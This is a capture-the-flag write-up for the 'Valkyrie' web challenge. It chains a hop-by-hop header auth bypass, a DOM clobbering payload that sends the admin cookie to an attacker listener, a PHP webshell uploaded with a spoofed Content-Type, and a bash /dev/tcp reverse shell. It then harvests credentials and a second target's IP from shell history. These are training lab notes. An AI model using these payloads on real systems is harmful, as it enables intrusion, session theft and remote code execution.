# Valkyrie

**Difficulty:** Insane | **Points:** 300 | **Category:** Web

---

## Overview

No source code. A cryptic description about a recruitment test. All we have is a URL.

## Reconnaissance

### First look

I visited the target and got a login page — "Personnel Access" with username/password fields and a "Create an account" link. Nothing fancy, no footer, no hints. I tried some default creds (`admin:admin`, `admin:password`) — nothing worked. So I created an account (`test:test1234`) and logged in.

The dashboard was empty:

```
Personnel Access                          Sign out

Welcome, test

There is nothing pending on your account at this time.
```

No features, no links, no upload, nothing. Dead end from the UI.

### Enumerating the page

I viewed the page source and noticed two things. First, the body tag:

```html
<body data-admin="0" data-user="test">
```

So there's an admin role — `data-admin="0"` means I'm not one. Good to know.

Second, at the bottom:

```html
<script src="/js/app.js"></script>
```

A JS file. I pulled it down:

```bash
curl -s http://TARGET:8080/js/app.js -o app.js
wc -l app.js
```

650 lines. I tried grepping for interesting patterns:

```bash
grep -n "api\|admin\|fetch\|endpoint\|url\|href" app.js
```

Got a few hits — references to some endpoints and fetch calls. But honestly, 650 lines of JS with tons of noise, I wasn't confident I saw everything. So I fed the whole file to an AI assistant: *"analyze this JS file and tell me anything security-relevant — hidden endpoints, suspicious functionality, anything unusual."*

That gave me the full map:

- **`/api/internal-notes.php`** — a hidden notes API, not linked in the UI
- **`/admin/candidates/`** — an admin-only file management section
- **`/admin/dashboard.php`** — the admin dashboard
- **Line 600: `var endpoint = window.telemetryUrl`** — a fetch call that reads from a variable that's never defined in the JS file. The AI flagged this as unusual. I didn't understand why yet, but I noted it down.

### Trying the endpoints

I tried accessing everything I found:

```bash
curl -s -I http://TARGET:8080/api/internal-notes.php
```

```
HTTP/1.1 302 Found
Location: /login.php
X-Request-Id: 38a9420142d3d4cd
```

302 redirect. Same for `/admin/dashboard.php` and `/admin/candidates/`. Even with my session cookie, the notes API still returned 302. These endpoints require a different kind of auth.

But I noticed something in the response headers — an `X-Request-Id` header. That's a request-correlation header, typically injected by a **reverse proxy** for log tracing. So there's a proxy between me and the backend.

I didn't know what to do with this yet. I tried a few things — sending custom headers, changing request methods, trying different paths — nothing worked. I went back to reading about `X-Request-Id` and reverse proxy architectures.

### Understanding the proxy

After researching, I learned that in many architectures, the backend uses proxy-injected headers to tell external requests apart from internal service calls:

- Request has `X-Request-Id` → came through the proxy → external → enforce auth
- Request missing `X-Request-Id` → didn't go through the proxy → internal service call → trusted, skip auth

If I can somehow make the proxy strip its own header after adding it, the backend will think my request is internal and skip authentication entirely.

That's when I found the **hop-by-hop header trick**. In HTTP/1.1, the `Connection` header lists headers that should be removed by the next proxy before forwarding (per RFC 7230 §6.1). If the proxy follows the spec, I can tell it to treat `X-Request-Id` as a hop-by-hop header — meaning it'll add it and then immediately strip it before forwarding.

## Hop-by-Hop Header Bypass

```bash
curl -s -H "Connection: X-Request-Id" http://TARGET:8080/api/internal-notes.php
```

What happens:

1. My request arrives at the proxy with `Connection: X-Request-Id`
2. The proxy adds `X-Request-Id: <random>` to the request (as it always does)
3. The proxy reads my `Connection` header and sees `X-Request-Id` listed
4. Per the spec, it removes `X-Request-Id` before forwarding
5. The backend receives a request with no `X-Request-Id` → thinks it's internal → skips auth

**200 OK.** Empty JSON array — no notes yet, but the bypass works. I now have unauthenticated access to the internal notes API.

Always check response headers — that `X-Request-Id` was the entire key to this step.

### Writing a note

I can now post notes that will appear on the admin dashboard:

```bash
# Post a test note
curl -s -X POST -H "Connection: X-Request-Id" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "body=test" \
  http://TARGET:8080/api/internal-notes.php

# Verify it's there
curl -s -H "Connection: X-Request-Id" http://TARGET:8080/api/internal-notes.php
```

The note is stored and rendered on the admin dashboard. Now the question is: are the notes sanitized? And who's looking at the admin dashboard?

## DOM Clobbering — Stealing the Admin Cookie

### Connecting the dots

From the JS analysis, I know:
- The admin dashboard renders notes
- The dashboard has a script that calls `fetch(window.telemetryUrl, ...)`
- `window.telemetryUrl` is never defined anywhere in the JS

If the notes aren't sanitized, I can inject HTML. And I remembered reading about **DOM clobbering** — in browsers, any HTML element with an `id` attribute is automatically accessible as `window.<id>`. So if I inject:

```html
<a id="telemetryUrl" href="http://MY_LISTENER:9999/">
```

This creates `window.telemetryUrl` as an HTMLAnchorElement. When the dashboard script runs `fetch(window.telemetryUrl, ...)`, the browser coerces the element to a string (its `href`), and the fetch goes to **my controlled URL** instead of the real telemetry endpoint.

### Why not just inject a `<script>` tag?

I actually tried that first — injected `<script>fetch('http://my-server/'+document.cookie)</script>` as a note. Didn't work. The admin dashboard has a Content Security Policy:

```
script-src 'nonce-<random>'; object-src 'none'; base-uri 'self'
```

Only scripts with the correct nonce execute. But there's no `connect-src` directive, so `fetch()` from existing scripts can go anywhere. DOM clobbering doesn't inject new scripts — it manipulates what an existing, trusted script already does.

### Setting up the listener

I set up a simple HTTP listener to catch the admin's cookie:

```bash
python3 -c "
from http.server import HTTPServer, BaseHTTPRequestHandler
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length)
        print(f'[+] COOKIE: {body.decode()}')
        self.send_response(200)
        self.end_headers()
    def log_message(self, *a): pass
HTTPServer(('0.0.0.0', 9999), H).serve_forever()
"
```

### Injecting the payload

```bash
curl -s -X POST -H "Connection: X-Request-Id" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'body=<a id="telemetryUrl" href="http://MY_LISTENER_IP:9999/">' \
  http://TARGET:8080/api/internal-notes.php
```

The challenge has an admin bot that visits the dashboard periodically. When it does, the DOM-clobbered `telemetryUrl` redirects the fetch to my listener, and I catch the session cookie:

```
[+] COOKIE: PHPSESSID=abc123def456...
```

## Using the Admin Cookie

### Enumerating the admin panel

With the stolen cookie, I started exploring the admin-only endpoints I found earlier:

```bash
curl -s -b "PHPSESSID=<stolen_cookie>" http://TARGET:8080/admin/dashboard.php
```

The admin dashboard loaded — I could see the notes I injected and the overall admin interface. I also checked the candidates section:

```bash
curl -s -b "PHPSESSID=<stolen_cookie>" http://TARGET:8080/admin/candidates/
```

This was a file upload feature for "candidate dossiers." It accepts file uploads — that's interesting.

### Trying to upload a webshell

The cookie I caught earlier leaked that the backend runs PHP (the cookie was `PHPSESSID`). So I tried uploading a PHP webshell:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php

curl -s -b "PHPSESSID=<stolen_cookie>" \
  -F "file=@shell.php" \
  http://TARGET:8080/admin/candidates/upload.php
```

**Rejected.** The upload only accepts PDF files. I tried changing the file extension to `.pdf` but kept the PHP content — still rejected. The backend is checking something.

### The Content-Type bypass

After some testing, I realized the backend only checks `$_FILES['file']['type']` — the Content-Type that the **client** sends in the multipart form. It doesn't check the actual file content or the extension.

So I uploaded my PHP webshell but lied about the Content-Type:

```bash
curl -s -b "PHPSESSID=<stolen_cookie>" \
  -F "file=@shell.php;type=application/pdf" \
  http://TARGET:8080/admin/candidates/upload.php
```

**Accepted.** The server saw `application/pdf` in the Content-Type and let it through. But the file is saved as `.php`, and when I access it, the server executes it as PHP.

Always remember: never trust client-supplied Content-Type for file validation. Real validation should check the extension, the magic bytes, and ideally re-process the file.

### Getting RCE

I confirmed code execution through the webshell:

```bash
curl -s -b "PHPSESSID=<stolen_cookie>" \
  "http://TARGET:8080/admin/candidates/shell.php?cmd=id"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

It works. Now I wanted a proper reverse shell to work more comfortably. I set up a listener on my machine:

```bash
nc -lvnp 4444
```

And triggered a reverse shell from the webshell:

```bash
curl -s -b "PHPSESSID=<stolen_cookie>" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/MY_IP/4444 0>&1'" \
  http://TARGET:8080/admin/candidates/shell.php
```

Got a shell back. First thing — grab the flag:

```bash
www-data@valkyrie:/$ cat /flag*
RPCTF{n07_b4d_4t_4ll}
```

Got the flag. But the challenge description said *"Once you are inside, your work is not done. What you find on the compromised machine will lead you to the next target."* So I'm not done yet.

## Post-Exploitation — Finding Part 2

### Looking for the next target

The description says there's another target to find. I started enumerating the system for anything useful — config files, history, anything that could point to the next step:

```bash
www-data@valkyrie:/$ cat /home/*/.bash_history
```

```
ssh stengo@165.22.205.255
rebok1234
```

Credentials — username `stengo` and password `rebok1234`, and an IP address `165.22.205.255`. But there's no port number here. I still didn't have the full picture — where exactly is this second challenge running?

I kept enumerating. Checked environment variables, config files, anything with an IP or URL:

```bash
www-data@valkyrie:/$ cat /etc/hosts
```

```
127.0.0.1    localhost
# target2: 165.22.205.255:1337
```

There it is — a comment in `/etc/hosts` with the port: `165.22.205.255:1337`. That's the second target. Combined with the credentials from `.bash_history` (`stengo:rebok1234`), I now have everything I need for Part 2: Valkyrie: Odin's Eye.

## Flag

```
RPCTF{n07_b4d_4t_4ll}
```

## What I learned

1. **Always check response headers.** The `X-Request-Id` header was the key to discovering the proxy architecture and the entire first step. Without it, I would have been stuck.

2. **Use AI to analyze large files.** I would've spent an hour reading 650 lines of JS. The AI found the hidden endpoints and the `window.telemetryUrl` reference in seconds. Don't waste time on things tools can do faster.

3. **When one injection doesn't work, try another class.** CSP blocked `<script>` tags, so I pivoted to DOM clobbering. Same result — different technique.

4. **Client-supplied Content-Type is not validation.** The upload check trusted what I told it. Lying about the Content-Type was all it took to upload a PHP shell.

5. **Don't stop at the flag.** The challenge description told me there's more. Checking `.bash_history` and `/etc/hosts` gave me the credentials and the target for Part 2. In real engagements, the flag is never the end.
